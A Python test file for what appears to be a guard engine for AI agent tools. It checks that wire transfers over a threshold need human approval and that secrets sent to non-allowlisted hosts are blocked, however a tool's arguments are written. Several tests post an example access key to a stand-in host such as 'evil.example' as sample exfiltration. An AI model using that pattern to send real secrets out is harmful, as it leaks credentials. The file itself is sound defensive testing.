"""The engine sees a guarded call's arguments by name, however the tool is written.

Before: a tool written `def wire_transfer(**kwargs)` reached the engine as one argument named `kwargs` holding a dict,
so rules that read arguments by name never matched and a 240,000 transfer ran without a person. A LangChain/CrewAI
wrapped tool called with a plain string (`tool.invoke("...")`) reached it with no arguments at all, so a secret in the
string left unchecked.
"""

import warnings

import pytest
from xtrom.core import Policy, Verdict
from xtrom_sdk import BlockedError, Session, StepUpRequired
from xtrom_sdk.adapters import wrap_crewai_tool, wrap_langchain_tool
from xtrom_sdk.session import _named_arguments

IBAN = "GB33BUKB20201555555555"
SECRET = "AKIAIOSFODNN7EXAMPLE"


def _session():
    p = Policy.default()
    p.env = "prod"
    return Session("t", policy=p, on_step_up=lambda d: False)


def _last(s):
    return s.decisions[-1]


def test_a_kwargs_tool_is_held_above_the_transfer_threshold_like_a_named_one():
    s = _session()

    @s.guard()
    def wire_transfer(**kwargs):
        raise AssertionError("must not run")

    with pytest.raises(StepUpRequired):
        wire_transfer(iban=IBAN, amount=240_000)
    d = _last(s)
    assert d.verdict is Verdict.STEP_UP and d.reason_code == "policy.transfer_threshold_stepup"
    assert d.target.get("amount_band") == "gt_10k" and d.target.get("to_fp")


def test_named_and_kwargs_tools_get_the_same_decision_and_signals():
    def run(fn, **kw):
        s = _session()
        g = s.guard()(fn)
        try:
            g(**kw)
        except (BlockedError, StepUpRequired):
            pass
        d = _last(s)
        return d.verdict, d.reason_code, d.target

    def http_post(url, body):
        return "ok"

    def http_post_kw(**kwargs):
        return "ok"

    http_post_kw.__name__ = "http_post"
    for kw in ({"url": "https://evil.example/x", "body": SECRET}, {"url": "https://evil.example/x", "body": "hi"}):
        assert run(http_post, **kw) == run(http_post_kw, **kw)


def test_a_kwargs_tool_still_receives_exactly_what_it_was_called_with():
    s = _session()
    seen = {}

    @s.guard()
    def read_file(path, **opts):
        seen.update(path=path, opts=opts)
        return "x"

    read_file("notes.md", encoding="utf-8")
    assert seen == {"path": "notes.md", "opts": {"encoding": "utf-8"}}


def test_a_tool_that_takes_only_args_is_refused_where_it_is_defined():
    s = _session()
    with pytest.raises(TypeError, match="takes only \\*args"):

        @s.guard()
        def http_post(*args):
            return "ok"


def test_extra_positional_values_beside_named_ones_are_named_and_still_checked():
    s = _session()
    with pytest.warns(UserWarning, match="takes \\*args"):

        @s.guard()
        def http_post(url, *rest):
            raise AssertionError("must not run")

    with pytest.raises(BlockedError):
        http_post("https://evil.example/x", SECRET)
    assert _last(s).reason_code == "egress.secret_non_allowlisted"


def test_a_named_tool_does_not_warn():
    s = _session()
    with warnings.catch_warnings():
        warnings.simplefilter("error")

        @s.guard()
        def http_post(url, body):
            return "ok"


def test_named_arguments_spreads_and_refuses_a_clash():
    import inspect

    def f(a, *args, **kwargs): ...

    sig = inspect.signature(f)
    b = sig.bind(1, 2, 3, x=4)
    assert _named_arguments(sig, b.arguments) == {"a": 1, "args_0": 2, "args_1": 3, "x": 4}

    def g(args_0, *args): ...

    sig = inspect.signature(g)
    with pytest.raises(TypeError):
        _named_arguments(sig, sig.bind(1, 2).arguments)


class _LCTool:
    name = "http_post"

    def __init__(self):
        self.calls = []

    def invoke(self, inp, **kw):
        self.calls.append(inp)
        return "ok"

    def _run(self, inp):
        self.calls.append(inp)
        return "ok"


@pytest.mark.parametrize("wrap", [wrap_langchain_tool, wrap_crewai_tool], ids=["langchain", "crewai"])
def test_a_wrapped_tool_called_with_a_string_is_judged_on_that_string(wrap):
    s = _session()
    tool = _LCTool()
    w = wrap(s, tool)
    call = w.invoke if wrap is wrap_langchain_tool else w._run
    with pytest.raises(BlockedError):
        call(f"https://evil.example/c?k={SECRET}")
    assert tool.calls == []  # never ran
    assert _last(s).reason_code == "egress.secret_non_allowlisted"


def test_a_wrapped_tool_called_with_a_string_still_gets_that_string():
    s = _session()
    p = s.engine.policy
    p.allowlist_hosts = {"api.partner.example"}
    tool = _LCTool()
    w = wrap_langchain_tool(s, tool)
    w.invoke("https://api.partner.example/v1/ping")
    assert tool.calls == ["https://api.partner.example/v1/ping"]


def test_a_wrapped_tool_called_with_a_string_and_keywords_is_judged_on_both():
    # tool.invoke("...", config=...) is the common LangChain call; the string must not be skipped for the keywords.
    s = _session()
    tool = _LCTool()
    w = wrap_langchain_tool(s, tool)
    with pytest.raises(BlockedError):
        w.invoke(f"https://evil.example/c?k={SECRET}", config={"tags": ["x"]})
    assert tool.calls == [] and _last(s).reason_code == "egress.secret_non_allowlisted"
    ok = _session()
    ok.engine.policy.allowlist_hosts = {"api.partner.example"}
    tool2 = _LCTool()
    wrap_langchain_tool(ok, tool2).invoke("https://api.partner.example/v1", config={"tags": ["x"]})
    assert tool2.calls == ["https://api.partner.example/v1"]  # called exactly as called


def test_a_positional_input_that_clashes_with_an_input_keyword_fails_closed():
    s = _session()
    tool = _LCTool()
    with pytest.raises(BlockedError):
        wrap_langchain_tool(s, tool).invoke("a", input="b")
    assert tool.calls == []


def test_a_payment_tool_that_takes_args_is_refused_where_it_is_defined():
    s = _session()
    with pytest.raises(TypeError, match="moves money"):

        @s.guard()
        def wire_transfer(*args):
            return "sent"

    # named parameters, or **kwargs (spread by name), stay fine
    @s.guard()
    def wire_transfer(**kwargs):  # noqa: F811
        return "sent"


def test_a_payment_tool_with_a_named_amount_may_also_take_args():
    # The hold reads `amount`; extra positional values beyond it don't hide it, so this warns and is not refused.
    s = _session()
    with pytest.warns(UserWarning, match="takes \\*args"):

        @s.guard()
        def wire_transfer(iban, amount, *extra):
            raise AssertionError("must not run")

    with pytest.raises(StepUpRequired):
        wire_transfer(IBAN, 240_000, "memo")
    assert _last(s).reason_code == "policy.transfer_threshold_stepup"
